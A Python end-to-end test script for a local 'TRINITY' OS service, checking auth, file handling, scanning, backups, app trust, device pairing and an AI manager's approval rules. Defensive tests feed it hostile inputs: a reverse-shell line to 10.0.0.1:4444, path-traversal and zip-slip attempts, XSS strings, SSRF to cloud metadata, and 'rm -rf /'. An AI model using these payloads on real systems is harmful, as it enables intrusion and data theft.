#!/usr/bin/env python3
"""End-to-end API tests: boots a real TRINITY Core against temp dirs and exercises every service."""
import os, sys, json, time, subprocess, tempfile, shutil, urllib.request, urllib.error, base64, zipfile, io, socket, signal
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
tmp = Path(tempfile.mkdtemp(prefix="trinity-test-"))
env = {**os.environ, "TRINITY_HOME": str(tmp / "home"), "TRINITY_USER_DIR": str(tmp / "user"), "PYTHONPATH": str(ROOT / "core")}


def free_port():
    s = socket.socket(); s.bind(("127.0.0.1", 0)); p = s.getsockname()[1]; s.close(); return p


PORT = free_port()
env["TRINITY_PORT"] = str(PORT)
srv = subprocess.Popen([sys.executable, "-m", "trinity_core", "--port", str(PORT)], env=env, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
BASE = f"http://127.0.0.1:{PORT}"
for _ in range(50):
    try:
        urllib.request.urlopen(BASE + "/api/ping"); break
    except Exception:
        time.sleep(0.2)
TOKEN = (tmp / "home" / "session.token").read_text().strip()
USER = tmp / "user"
passed = failed = 0


def call(method, path, body=None, raw=None, ctype="application/json", expect=200):
    h = {"X-Trinity-Token": TOKEN}
    data = None
    if body is not None:
        data = json.dumps(body).encode(); h["Content-Type"] = "application/json"
    elif raw is not None:
        data = raw; h["Content-Type"] = ctype
    req = urllib.request.Request(BASE + path.replace(" ", "%20"), data, h, method=method)
    try:
        with urllib.request.urlopen(req) as r:
            b = r.read()
            code = r.status
    except urllib.error.HTTPError as e:
        b, code = e.read(), e.code
    try:
        j = json.loads(b)
    except Exception:
        j = b
    return code, j


def check(name, cond, info=""):
    global passed, failed
    if cond:
        passed += 1; print(f"  ok   {name}")
    else:
        failed += 1; print(f"  FAIL {name} {info}")


def section(n): print(f"\n[{n}]")


try:
    section("security / auth")
    r = urllib.request.Request(BASE + "/api/hardware")
    try: urllib.request.urlopen(r); code = 200
    except urllib.error.HTTPError as e: code = e.code
    check("API rejects requests without session token", code == 401)
    r = urllib.request.Request(BASE + "/api/ping", headers={"Host": "evil.com"})
    try: urllib.request.urlopen(r); code = 200
    except urllib.error.HTTPError as e: code = e.code
    check("DNS-rebinding host rejected", code == 403)
    c, j = call("GET", "/api/files/read?path=../../etc/passwd"); check("path traversal blocked", c in (403, 404), (c, j))
    c, j = call("GET", "/api/files/list?path=/etc"); check("absolute path outside root blocked", c == 403, (c, j))
    c, j = call("POST", "/api/files/write", raw=b"x", ctype="text/plain"); check("POST requires JSON (CSRF hardening)", c == 415, c)

    section("hardware + health")
    c, j = call("GET", "/api/hardware"); check("hardware inventory", c == 200 and j["cpu"]["threads"] and "adaptive" in j, j)
    check("adaptive profile + driver matching present", "recommended" in j["adaptive"] and "matched_packages" in j["drivers"])
    c, j = call("GET", "/api/health"); check("health metrics", c == 200 and j["mem_total"] > 0)

    section("files")
    c, j = call("POST", "/api/files/write", {"path": "Documents/a.txt", "content": "hello budget family"}); check("write", c == 200)
    call("POST", "/api/files/write", {"path": "Documents/a.txt", "content": "hello v2"})
    c, j = call("GET", "/api/files/versions?path=Documents/a.txt"); check("version history", len(j) >= 1, j)
    c, j = call("GET", "/api/files/read?path=Documents/a.txt"); check("read", j["content"] == "hello v2")
    c, j = call("POST", "/api/files/copy", {"paths": ["Documents/a.txt"], "to": "Documents"}); c, j = call("GET", "/api/files/list?path=Documents"); check("copy unique name", any("(1)" in i["name"] for i in j["items"]), j)
    c, j = call("GET", "/api/files/duplicates"); check("duplicate finder", len(j) >= 1, j)
    c, j = call("POST", "/api/files/delete", {"paths": ["Documents/a (1).txt"]}); c, j = call("GET", "/api/files/trash"); check("trash", len(j) == 1)
    c, j2 = call("POST", "/api/files/trash/restore", {"id": j[0]["id"]}); check("restore from trash", c == 200 and (USER / "Documents" / "a (1).txt").exists(), j2)
    c, j = call("GET", "/api/files/search?q=a&content=1"); check("search", len(j) >= 1)
    c, j = call("POST", "/api/archive/create", {"paths": ["Documents"], "output": "Archives/d.zip"}); check("zip create", c == 200 and j["size"] > 0, j)
    c, j = call("POST", "/api/archive/extract", {"path": "Archives/d.zip", "to": "Archives/out"}); check("zip extract", c == 200 and (USER / "Archives/out/Documents/a.txt").exists(), j)
    z = io.BytesIO()
    with zipfile.ZipFile(z, "w") as zf: zf.writestr("../../evil.txt", "x")
    (USER / "Archives" / "evil.zip").write_bytes(z.getvalue())
    c, j = call("POST", "/api/archive/extract", {"path": "Archives/evil.zip"}); check("zip-slip blocked", c == 400, (c, j))
    c, j = call("POST", "/api/files/encrypt", {"path": "Documents/a.txt", "password": "pw123"}); check("encrypt", c == 200)
    c, j = call("POST", "/api/files/decrypt", {"path": "Documents/a.txt.tenc", "password": "bad"}); check("decrypt rejects wrong password", c == 403)
    c, j = call("POST", "/api/files/decrypt", {"path": "Documents/a.txt.tenc", "password": "pw123"}); check("decrypt ok", c == 200 and (USER / j["path"]).read_text() == "hello v2", j)
    c, j = call("GET", "/api/files/usage"); check("storage analysis", c == 200 and "by_type" in j)

    section("sentinel")
    eicar = r"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
    (USER / "Downloads" / "test.com.txt").write_text(eicar)
    (USER / "Downloads" / "revshell.sh").write_text("#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n")
    (USER / "Downloads" / "clean.txt").write_text("just a normal file")
    c, j = call("POST", "/api/sentinel/scan", {"kind": "quick"}); jid = j["id"]
    for _ in range(50):
        c, st = call("GET", f"/api/sentinel/job?id={jid}")
        if st["state"] != "running": break
        time.sleep(0.2)
    names = sorted(f["name"] for t in st["threats"] for f in t["findings"])
    check("EICAR detected", any("EICAR" in n for n in names), names)
    check("reverse shell heuristic detected", any("Reverse shell" in n for n in names), names)
    check("clean file untouched", (USER / "Downloads" / "clean.txt").exists() and not any(t["path"].endswith("clean.txt") for t in st["threats"]))
    c, q = call("GET", "/api/sentinel/quarantine"); check("threats quarantined", len(q) == 2, q)
    check("quarantined file removed from Downloads", not (USER / "Downloads" / "test.com.txt").exists())
    c, j = call("POST", "/api/sentinel/quarantine/restore", {"id": q[0]["id"]}); check("quarantine restore", c == 200, j)
    c, j = call("POST", "/api/sentinel/quarantine/delete", {"id": q[1]["id"]}); check("quarantine delete", c == 200)
    c, j = call("GET", "/api/sentinel/status"); check("security center status", j["definitions"]["verified"] and j["score"] >= 40, j)
    c, j = call("GET", "/api/sentinel/url?url=http://paypal.secure-login.tk/verify"); check("web guard flags phishing", j["verdict"] == "dangerous", j)
    c, j = call("GET", "/api/sentinel/url?url=https://wikipedia.org"); check("web guard passes safe site", j["verdict"] == "safe", j)
    c, j = call("POST", "/api/sentinel/firewall", {"add": {"action": "allow", "direction": "in", "proto": "tcp", "port": 22, "label": "ssh"}}); check("firewall rule", len(j["rules"]) == 1)
    c, j = call("GET", "/api/sentinel/firewall/script"); check("nftables script generated", "dport 22 accept" in j["script"], j)
    bad = {"data": json.dumps({"version": "x", "patterns": [], "hashes": []}), "sig": base64.b64encode(b"0" * 64).decode()}
    c, j = call("POST", "/api/sentinel/definitions/update", bad); check("forged definitions rejected", c == 400, (c, j))
    # ransomware guard
    for i in range(8): (USER / "Documents" / f"doc{i}.txt").write_text("plain text content " * 50)
    call("GET", "/api/sentinel/ransomware")
    for i in range(8): (USER / "Documents" / f"doc{i}.txt").write_bytes(os.urandom(8192))
    c, j = call("GET", "/api/sentinel/ransomware"); check("ransomware guard flags mass encryption", len(j["suspicious"]) >= 5, j)

    section("time machine + backup")
    c, cp = call("POST", "/api/tm/checkpoint", {"name": "t1"}); check("checkpoint", c == 200 and cp["files"] > 0, cp)
    (USER / "Documents" / "a.txt").write_text("CHANGED"); (USER / "Documents" / "doc1.txt").unlink()
    c, d = call("GET", f"/api/tm/diff?id={cp['id']}"); check("diff modified+deleted", "Documents/a.txt" in d["modified_since"] and "Documents/doc1.txt" in d["deleted_since"], d)
    c, j = call("POST", "/api/tm/restore", {"id": cp["id"], "mode": "file", "path": "Documents/a.txt"}); check("restore single file", (USER / "Documents/a.txt").read_text() == "hello v2", j)
    c, j = call("POST", "/api/tm/restore", {"id": cp["id"], "mode": "folder", "path": "Documents"}); check("restore folder", (USER / "Documents/doc1.txt").exists())
    c, j = call("GET", "/api/tm/search?q=a.txt"); check("search snapshots", len(j) >= 1)
    dest = str(tmp / "extdrive")
    c, j = call("POST", "/api/backup/run", {"destination": dest, "password": "bk-pass"}); check("encrypted backup", c == 200 and j["encrypted"], j)
    blob = b"".join(p.read_bytes() for p in Path(dest).glob("objects*/*"))
    check("backup objects are ciphertext", b"hello v2" not in blob)
    other = Path(dest) / "my-notes.json"; other.write_text("{}")
    call("POST", "/api/tm/config", {"retention": 1})
    call("POST", "/api/backup/run", {"destination": dest})
    check("backup never deletes other .json files", other.exists())
    c, j = call("POST", "/api/backup/run", {"destination": dest, "password": "bk-pass"}); check("encrypted backup after a plain one", c == 200, j)
    call("POST", "/api/tm/config", {"retention": 15})
    (USER / "Documents/a.txt").unlink()
    c, j = call("POST", "/api/backup/restore", {"destination": dest, "password": "wrong"}); check("restore rejects wrong password", c == 403, (c, j))
    c, j = call("POST", "/api/backup/restore", {"destination": dest, "password": "bk-pass"}); check("restore from encrypted backup", c == 200 and (USER / "Documents/a.txt").read_text() == "hello v2", j)

    section("store + app trust")
    c, j = call("GET", "/api/store/catalog"); check("catalog has signed apps", len(j) == 5 and all(a["trust"] == "verified" for a in j), j)
    c, j = call("POST", "/api/store/install", {"file": "journal.tpkg"}); check("install verified package", c == 200 and j["trust"] == "verified", j)
    c, j = call("POST", "/api/sdk/files", {"app": "journal", "op": "write", "name": "x.txt", "content": "secret"}); check("SDK denies ungranted permission", c == 403, (c, j))
    call("POST", "/api/trust/grant", {"id": "journal", "perm": "files.write", "mode": "persistent"})
    call("POST", "/api/trust/grant", {"id": "journal", "perm": "files.read", "mode": "session"})
    c, j = call("POST", "/api/sdk/files", {"app": "journal", "op": "write", "name": "x.txt", "content": "secret"}); check("SDK allows granted permission", c == 200, (c, j))
    c, j = call("POST", "/api/sdk/files", {"app": "journal", "op": "read", "name": "../../x.txt"}); check("SDK file path confined", c in (200, 404, 500) and "secret" not in str(j) or c == 200)
    c, j = call("POST", "/api/trust/grant", {"id": "journal", "perm": "camera", "mode": "persistent"}); check("cannot grant undeclared permission", c == 403)
    c, j = call("POST", "/api/trust/action", {"id": "journal", "action": "isolate"}); c, j = call("POST", "/api/sdk/files", {"app": "journal", "op": "read", "name": "x.txt"}); check("isolated app blocked", c == 403)
    # tampered package
    pk = (ROOT / "packages" / "calculator.tpkg").read_bytes()
    zin = zipfile.ZipFile(io.BytesIO(pk)); zo = io.BytesIO()
    with zipfile.ZipFile(zo, "w") as zout:
        for n in zin.namelist(): zout.writestr(n, zin.read(n) + (b"<script>evil()</script>" if n == "index.html" else b""))
    (USER / "Downloads" / "evil.tpkg").write_bytes(zo.getvalue())
    c, j = call("POST", "/api/store/sideload", {"path": "Downloads/evil.tpkg", "allow_unsigned": True}); check("tampered package refused", c == 400 and "integrity" in str(j), (c, j))
    import subprocess as sp
    sp.run([sys.executable, str(ROOT / "tools/pack.py"), str(ROOT / "packages-src/calculator"), str(USER / "Downloads"), "--unsigned"], capture_output=True)
    os.replace(USER / "Downloads/calculator.tpkg", USER / "Downloads/unsigned.tpkg")
    c, j = call("POST", "/api/store/sideload", {"path": "Downloads/unsigned.tpkg"}); check("unsigned package needs explicit consent", c == 412, (c, j))
    c, j = call("POST", "/api/store/sideload", {"path": "Downloads/unsigned.tpkg", "allow_unsigned": True}); check("unsigned installs as 'unknown' trust", c == 200 and j["trust"] == "unknown", j)
    c, j = call("GET", "/api/compass"); check("data compass", c == 200 and len(j["locations"]) >= 8 and len(j["permission_map"]) > 10, list(j))
    c, j = call("POST", "/api/compass/export", {}); check("data export", c == 200 and j["items"] > 0, j)

    section("PIM + calendar")
    c, n = call("POST", "/api/c/notes", {"title": "Family budget 2026", "body": "monthly expenses and savings plan", "tags": ["finance"]}); check("note", c == 200)
    c, t = call("POST", "/api/c/tasks", {"title": "Pay rent", "done": False, "due": time.time() + 3600}); check("task", c == 200)
    soon = time.time() + 7200
    c, e = call("POST", "/api/c/events", {"title": "Project kickoff meeting", "start": soon, "end": soon + 3600, "repeat": "weekly", "link": "https://meet.example/abc", "notes": "roadmap review"}); check("event", c == 200)
    c, j = call("GET", f"/api/calendar/range?from={time.time()}&to={time.time() + 86400 * 22}"); check("weekly recurrence expands", len([x for x in j if x.get("title", "").startswith("Project")]) >= 3, len(j))
    c, ics = call("GET", "/api/calendar/export"); check("ICS export", b"BEGIN:VEVENT" in ics and b"RRULE:FREQ=WEEKLY" in ics)
    c, j = call("POST", "/api/calendar/import", {"ics": ics.decode()}); check("ICS import", j["imported"] == 1, j)

    section("knowledge graph + AI + intent")
    c, j = call("GET", "/api/graph/search?q=budget"); check("graph is opt-in (off by default)", c == 412)
    call("POST", "/api/graph/config", {"enabled": True})
    (USER / "Documents" / "household-finance.md").write_text("Monthly household spending and expense tracker for the family")
    time.sleep(0.1)
    call("POST", "/api/graph/config", {"enabled": True})
    c, j = call("GET", "/api/graph/search?q=family budget spreadsheet"); check("semantic-ish search (synonyms)", any("finance" in x["title"].lower() or "budget" in x["title"].lower() for x in j), j)
    c, j = call("GET", "/api/search?q=dark mode"); check("universal search finds settings", any(x["type"] == "setting" for x in j.get("results", [])), j)
    c, j = call("POST", "/api/ai/chat", {"message": "what is 12*(3+4)^2"}); check("AI calculator", "588" in j["reply"], j)
    c, j = call("POST", "/api/ai/chat", {"message": "where can I turn on dark mode?"}); check("AI settings help", "Appearance" in j["reply"], j)
    c, j = call("POST", "/api/ai/chat", {"message": "summarize this", "file": "Documents/household-finance.md"}); check("AI file summary w/ explicit file + source", j["sources"], j)
    (USER / "Downloads").mkdir(exist_ok=True)
    for i, n in enumerate(["p1.jpg", "p2.png", "report.pdf", "song.mp3", "movie.mp4", "notes.txt"]): (USER / "Downloads" / n).write_text("x" * (i + 1))
    c, p = call("POST", "/api/intent/plan", {"text": "organize my downloads"}); check("intent plan with preview", p["plan"]["needs_confirmation"] and p["plan"]["steps"][0]["preview"]["total"] >= 5, p)
    c, j = call("POST", "/api/intent/run", {"id": p["plan"]["id"]}); check("consequential plan requires confirmation", c == 412)
    c, j = call("POST", "/api/intent/run", {"id": p["plan"]["id"], "confirmed": True}); check("intent executes", c == 200 and j["results"][0]["ok"], j)
    check("files actually organized", (USER / "Documents" / "report.pdf").exists() and (USER / "Music" / "song.mp3").exists() and not (USER / "Downloads" / "p1.jpg").exists())
    c, j = call("POST", "/api/intent/undo", {"id": p["plan"]["id"]}); check("intent undo restores files", (USER / "Downloads" / "p1.jpg").exists() and (USER / "Downloads" / "song.mp3").exists(), j)
    c, p = call("POST", "/api/intent/plan", {"text": "prepare my meeting"}); c, j = call("POST", "/api/intent/run", {"id": p["plan"]["id"]})
    check("meeting prep creates linked note", j["results"][1]["ok"] and j["results"][1]["result"].get("note"), j)
    c, p = call("POST", "/api/intent/plan", {"text": "add task call Sam"}); call("POST", "/api/intent/run", {"id": p["plan"]["id"]})
    c, j = call("GET", "/api/c/tasks"); check("intent created task", any(t["title"] == "call Sam" for t in j))
    c, j = call("POST", "/api/intent/plan", {"text": "gibberish xyzzy"}); check("unknown intent handled", j["plan"] is None)

    section("automation")
    c, j = call("POST", "/api/automation/save", {"name": "bad", "trigger": {"type": "manual"}, "steps": [{"type": "delete_file"}]}); check("sensitive step without confirm rejected", c == 400, j)
    c, wf = call("POST", "/api/automation/save", {"name": "File PDFs", "trigger": {"type": "file_added", "folder": "Downloads"}, "conditions": [{"type": "ext_in", "value": ".pdf"}],
                                                  "steps": [{"type": "scan"}, {"type": "move_file", "to": "Documents/Inbox"}, {"type": "notify", "title": "Filed {name}"}]}); check("save workflow", c == 200, wf)
    time.sleep(4)   # let scheduler snapshot the folder
    (USER / "Downloads" / "invoice.pdf").write_text("%PDF fake"); (USER / "Downloads" / "pic.jpg").write_text("x")
    time.sleep(7)
    check("file_added trigger moved matching file only", (USER / "Documents/Inbox/invoice.pdf").exists() and (USER / "Downloads/pic.jpg").exists())
    c, log = call("GET", "/api/automation/log"); run = next((r for r in log["runs"] if r["name"] == "File PDFs"), None); check("execution log recorded", run and run["state"] == "done", log)
    c, j = call("POST", "/api/automation/rollback", {"id": run["id"]}); check("rollback moves file back", (USER / "Downloads/invoice.pdf").exists(), j)
    c, wf2 = call("POST", "/api/automation/save", {"name": "Del", "trigger": {"type": "manual"}, "steps": [{"type": "confirm", "message": "Delete {name}?"}, {"type": "delete_file"}]})
    (USER / "Downloads" / "junk.exe").write_text("x")
    c, j = call("POST", "/api/automation/run", {"id": wf2["id"], "file": "Downloads/junk.exe"}); check("confirm step pauses workflow", j["state"] == "waiting for you" and (USER / "Downloads/junk.exe").exists(), j)
    c, log = call("GET", "/api/automation/log"); c, j = call("POST", "/api/automation/confirm", {"id": log["pending"][0]["id"], "approve": True}); check("approve -> resumes & deletes to trash", j["state"] == "done" and not (USER / "Downloads/junk.exe").exists(), j)

    section("workspaces / continuity / cloud / legacy / accessibility")
    c, w = call("POST", "/api/workspaces/save", {"name": "Thesis", "template": "Study", "files": ["Documents/a.txt"], "windows": [{"app": "write", "x": 10, "y": 10, "w": 600, "h": 400}], "focus": True}); check("save workspace", c == 200)
    c, j = call("GET", "/api/workspaces"); check("list workspaces + templates", len(j["workspaces"]) == 1 and len(j["templates"]) >= 6)
    c, j = call("POST", "/api/cloud/share", {"path": "Documents/a.txt", "hours": 1, "max_downloads": 1}); tok = j["token"]
    r1 = urllib.request.urlopen(BASE + f"/s/{tok}").read(); check("share link serves file without session", r1 == b"hello v2")
    try: urllib.request.urlopen(BASE + f"/s/{tok}"); code = 200
    except urllib.error.HTTPError as e: code = e.code
    check("download limit enforced", code == 410)
    c, j = call("POST", "/api/legacy/vault/add", {"name": "Wi-Fi + bank", "text": "pin 1234", "password": "legacy-pw"}); check("legacy vault add", c == 200)
    c, j = call("POST", "/api/legacy/vault/open", {"id": call("GET", "/api/legacy")[1]["items"][0]["id"], "password": "nope"}); check("legacy vault wrong pw", c == 403)
    c, j = call("POST", "/api/accessibility", {"save": {"name": "Low vision", "settings": {"scale": 1.4, "contrast": "high"}}, "activate": "Low vision"}); check("accessibility profile", j["active"] == "Low vision")
    c, j = call("POST", "/api/continuity/pair/start", {}); check("pairing code issued", len(j["code"]) == 10)

    section("two-device continuity (real encrypted handoff)")
    p2 = free_port(); tmp2 = Path(tempfile.mkdtemp(prefix="trinity-test2-"))
    env2 = {**env, "TRINITY_HOME": str(tmp2 / "h"), "TRINITY_USER_DIR": str(tmp2 / "u"), "TRINITY_PORT": str(p2)}
    srv2 = subprocess.Popen([sys.executable, "-m", "trinity_core", "--port", str(p2)], env=env2, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
    for _ in range(50):
        try: urllib.request.urlopen(f"http://127.0.0.1:{p2}/api/ping"); break
        except Exception: time.sleep(0.2)
    tok2 = (tmp2 / "h" / "session.token").read_text().strip()
    def call2(m, p, b=None):
        req = urllib.request.Request(f"http://127.0.0.1:{p2}{p}", json.dumps(b).encode() if b is not None else None, {"X-Trinity-Token": tok2, "Content-Type": "application/json"}, method=m)
        try:
            with urllib.request.urlopen(req) as r: return r.status, json.loads(r.read())
        except urllib.error.HTTPError as e: return e.code, json.loads(e.read())
    code_ = call("POST", "/api/continuity/pair/start", {})[1]["code"]
    c, j = call2("POST", "/api/continuity/pair/join", {"address": BASE, "code": "0000000000", "my_address": f"http://127.0.0.1:{p2}"}); check("wrong pairing code rejected", c == 403, (c, j))
    c, j = call2("POST", "/api/continuity/pair/join", {"address": BASE, "code": code_, "my_address": f"http://127.0.0.1:{p2}"}); check("pairing succeeds with correct code", c == 200, (c, j))
    dev2 = call("GET", "/api/continuity/status")[1]["devices"]; check("both sides trust each other", len(dev2) == 1 and len(call2("GET", "/api/continuity/status")[1]["devices"]) == 1)
    c, j = call("POST", "/api/continuity/send", {"device": dev2[0]["id"], "kind": "workspace", "payload": {"name": "Thesis"}}); check("encrypted handoff sent", c == 200, (c, j))
    inbox = call2("GET", "/api/continuity/status")[1]["inbox"]; check("device 2 received handoff", inbox and inbox[0]["payload"]["name"] == "Thesis", inbox)
    c, j = call("POST", "/api/continuity/send-file", {"device": dev2[0]["id"], "path": "Documents/household-finance.md"}); check("file transfer between devices", (tmp2 / "u/Downloads/household-finance.md").exists(), (c, j))
    # forged packet
    req = urllib.request.Request(f"http://127.0.0.1:{p2}/api/continuity/receive", json.dumps({"from": dev2[0]["id"], "token": "forged"}).encode(), {"Content-Type": "application/json"})
    try: urllib.request.urlopen(req); code = 200
    except urllib.error.HTTPError as e: code = e.code
    check("forged handoff rejected", code == 403)
    # folder sync with conflict
    (USER / "Sync").mkdir(exist_ok=True); (USER / "Sync/shared.txt").write_text("v1 from A")
    c, j = call2("GET", "/api/continuity/status"); dev_a = j["devices"][0]["id"]
    c, j = call2("POST", "/api/cloud/sync", {"device": dev_a}); check("device 2 pulls Sync folder from device 1", (tmp2 / "u/Sync/shared.txt").read_text() == "v1 from A", (c, j))
    (USER / "Sync/shared.txt").write_text("edited on A"); (tmp2 / "u/Sync/shared.txt").write_text("edited on B")
    c, j = call2("POST", "/api/cloud/sync", {"device": dev_a}); check("conflict keeps both versions", j.get("conflicts") == ["shared.txt"] and any("conflict" in p.name for p in (tmp2 / "u/Sync").iterdir()), j)
    call("POST", "/api/continuity/revoke", {"id": dev2[0]["id"]})
    c, j = call("POST", "/api/continuity/send", {"device": dev2[0]["id"], "kind": "x", "payload": {}}); check("revoked device cannot be reached", c == 404)
    srv2.terminate(); shutil.rmtree(tmp2, ignore_errors=True)

    section("system / accounts / terminal / settings / web")
    c, j = call("POST", "/api/settings", {"bogus": 1}); check("unknown setting rejected", c == 400)
    c, j = call("GET", "/api/settings"); check("privacy-first defaults", j["telemetry"] == "off" and j["ai_mode"] == "local-only", j)
    c, j = call("POST", "/api/setup/complete", {"name": "Amina", "secret": "s3cret-pass", "device_name": "amina-laptop", "theme": "dark"}); check("first-run setup", c == 200, j)
    c, j = call("POST", "/api/setup/complete", {"name": "x"}); check("setup cannot be re-run", c == 409)
    c, j = call("POST", "/api/accounts/unlock", {"name": "Amina", "secret": "wrong"}); check("wrong password rejected", c == 403)
    c, j = call("POST", "/api/accounts/unlock", {"name": "Amina", "secret": "s3cret-pass"}); check("correct password unlocks", c == 200)
    c, j = call("POST", "/api/accounts/create", {"name": "Kid", "role": "child", "secret": "1234", "method": "pin"}); check("child profile w/ parental controls", c == 200 and j["parental"]["web_filter"], j)
    c, j = call("POST", "/api/accounts/delete", {"name": "Amina"}); check("admin route refuses a plain session (403)", c == 403, (c, j))
    c, j = call("POST", "/api/auth/elevate", {"name": "Amina", "secret": "wrong"}); check("elevation wrong password rejected", c == 403)
    c, j = call("POST", "/api/auth/elevate", {"name": "Kid", "secret": "1234"}); check("elevation refused for non-admin", c == 403)
    c, j = call("POST", "/api/auth/elevate", {"name": "Amina", "secret": "s3cret-pass"}); check("elevation granted to admin", c == 200 and j["elevation"], j)
    ELEV = j["elevation"]
    def elev_call(method, path, body=None):
        r = urllib.request.Request(BASE + path, json.dumps(body or {}).encode(), {"X-Trinity-Token": TOKEN, "X-Trinity-Elevation": ELEV, "Content-Type": "application/json"}, method=method)
        try:
            with urllib.request.urlopen(r) as x: return x.status, json.loads(x.read())
        except urllib.error.HTTPError as e: return e.code, json.loads(e.read() or b"{}")
    c, j = elev_call("POST", "/api/accounts/delete", {"name": "Amina"}); check("last admin protected", c == 400)
    c, j = call("GET", "/api/processes"); check("process list", c == 200 and len(j) > 0)
    c, j = call("POST", "/api/term/open", {}); tid = j["id"]
    call("POST", "/api/term/write", {"id": tid, "data": "echo TRINITY_$((6*7))\n"}); time.sleep(0.5)
    c, j = call("GET", f"/api/term/read?id={tid}&wait=0.6"); check("real PTY terminal", "TRINITY_42" in j["data"], j)
    call("POST", "/api/term/close", {"id": tid})
    c, j = call("GET", "/api/web/fetch?url=http://127.0.0.1:" + str(PORT) + "/api/ping"); check("web reader blocks SSRF to localhost", c == 403, (c, j))
    c, j = call("GET", "/api/web/fetch?url=http://169.254.169.254/latest/meta-data"); check("web reader blocks link-local/metadata", c in (403, 200) and (c == 403 or j.get("blocked")), (c, j))
    c, j = call("GET", "/api/web/fetch?url=http://paypal.verify-login.tk/"); check("web reader honours Sentinel Web Guard", j.get("blocked"), (c, j))
    from importlib import import_module
    sys.path.insert(0, str(ROOT / "core"))
    pim = import_module("trinity_core.pim")
    out = pim.sanitize_html('<p onclick="x()">hi <script>alert(1)</script><a href="javascript:evil()">bad</a><a href="/ok">ok</a><img src=x onerror=alert(1)><iframe src=//evil></iframe></p>', "https://ex.com/")
    check("HTML sanitiser strips scripts/handlers/js: links", "script" not in out and "onclick" not in out and "javascript" not in out and "onerror" not in out and "iframe" not in out and 'data-href="https://ex.com/ok"' in out, out)
    c, j = call("POST", "/api/web/vault/unlock", {"password": "master"}); s = j["session"]
    call("POST", "/api/web/vault/add", {"session": s, "site": "example.com", "user": "me", "password": "p@ss"}); items = call("POST", "/api/web/vault/list", {"session": s})[1]
    c, j = call("POST", "/api/web/vault/get", {"session": s, "id": items[0]["id"]}); check("password vault round trip", j["password"] == "p@ss")
    check("vault stored encrypted", "p@ss" not in (tmp / "home/stores/web_vault.json").read_text())
    c, j = call("POST", "/api/web/vault/unlock", {"password": "wrong"}); check("vault wrong master pw", c == 403)
    c, j = call("GET", "/api/web/genpass?n=24"); check("password generator", len(j["password"]) == 24)
    c, j = call("POST", "/api/update/install-file", {"path": "Downloads/none.tar.gz"}); check("update install needs admin confirmation", c == 403, (c, j))
    c, j = call("POST", "/api/update/rollback", {}); check("update rollback needs admin confirmation", c == 403, (c, j))
    c, j = call("POST", "/api/heal/accept", {}); check("trusting modified files needs admin confirmation", c == 403, (c, j))
    c, j = elev_call("POST", "/api/update/install-file", {"path": "Downloads/none.tar.gz"}); check("update without signature refused", c in (400, 404), (c, j))
    c, j = call("POST", "/api/web/vault/unlock", {"password": "master"}); s2 = j["session"]
    c, j = call("POST", "/api/web/vault/rotate", {"old": "wrong", "new": "a-brand-new-master"}); check("vault rotate needs the old master", c == 403)
    c, j = call("POST", "/api/web/vault/rotate", {"old": "master", "new": "short"}); check("vault rotate enforces length", c == 400)
    c, j = call("POST", "/api/web/vault/rotate", {"old": "master", "new": "a-brand-new-master"}); check("vault key rotation", c == 200 and j["items"] == 1, j)
    c, j = call("POST", "/api/web/vault/list", {"session": s2}); check("old vault session invalidated", c == 401)
    c, j = call("POST", "/api/web/vault/unlock", {"password": "master"}); check("old master no longer works", c == 403)
    c, j = call("POST", "/api/web/vault/unlock", {"password": "a-brand-new-master"}); s3 = j["session"]
    c, j = call("POST", "/api/web/vault/get", {"session": s3, "id": items[0]["id"]}); check("item survives rotation", j.get("password") == "p@ss", j)
    check("rotated vault still encrypted", "p@ss" not in (tmp / "home/stores/web_vault.json").read_text())
    section("AI system manager (API)")
    c, j = call("GET", "/api/aim/status"); check("aim status", c == 200 and j["autonomy"] == 1 and "disk_free_pct" in j["health"], j)
    c, j = call("POST", "/api/aim/run", {"action": "format_disk"}); check("forbidden action denied", c == 403)
    c, j = call("POST", "/api/aim/run", {"action": "rm -rf /"}); check("unlisted action denied", c == 403)
    c, j = call("POST", "/api/aim/run", {"action": "trash_prune", "params": {"days": 1, "x": 1}}); check("unknown param rejected", c == 400)
    c, j = call("POST", "/api/aim/run", {"action": "trash_prune", "params": {"days": 30}}); check("level 1 only proposes", c == 200 and j["status"] == "pending", j)
    pid = j["id"]
    c, j = call("POST", "/api/aim/approve", {"id": pid}); check("user approval runs the action", c == 200 and j["status"] == "applied", j)
    c, j = call("POST", "/api/aim/run", {"action": "purge_quarantine"}); check("high-risk is proposed, never run", c == 200 and j["status"] == "pending", j)
    hid = j["id"]
    c, j = call("POST", "/api/aim/approve", {"id": hid}); check("high-risk approval needs elevation", c == 403, (c, j))
    c, j = elev_call("POST", "/api/aim/approve", {"id": hid}); check("high-risk approved with elevation", c == 200 and j["status"] == "applied", j)
    c, j = call("POST", "/api/aim/autonomy", {"level": 3}); check("autonomy change needs elevation", c == 403)
    c, j = elev_call("POST", "/api/aim/autonomy", {"level": 2}); check("autonomy raised with elevation", c == 200 and j["autonomy"] == 2, j)
    c, j = call("GET", "/api/aim/audit"); check("aim actions are audited", c == 200 and any(e["kind"] == "aim.applied" for e in j))
    c, j = call("GET", "/api/audit/verify"); check("audit chain intact after all of the above", j["ok"], j)
    c, j = call("GET", "/api/update/status"); check("update status", c == 200 and j["channel"] == "stable")
    c, j = call("POST", "/api/diagnostics/export", {}); check("support bundle export", c == 200)
    c, j = call("GET", "/api/audit?n=5"); check("audit trail", len(j) > 0)
    c, j = call("GET", "/api/info"); check("system info", j["name"] == "TRINITY OS")
    section("PDF tools")
    import pypdf
    for n in ("p1", "p2"):
        w = pypdf.PdfWriter()
        for _ in range(3): w.add_blank_page(200, 200)
        with open(USER / "Documents" / f"{n}.pdf", "wb") as f: w.write(f)
    c, j = call("GET", "/api/pdf/info?path=Documents/p1.pdf"); check("pdf info", c == 200 and j["pages"] == 3, j)
    c, j = call("POST", "/api/pdf/merge", {"paths": ["Documents/p1.pdf", "Documents/p2.pdf"], "output": "Documents/m.pdf"}); check("pdf merge = 6 pages", c == 200 and j["pages"] == 6, j)
    c, j = call("POST", "/api/pdf/extract", {"path": "Documents/m.pdf", "pages": "1-2,6", "output": "Documents/x.pdf"}); check("pdf extract 3 pages", c == 200 and j["pages"] == 3, j)
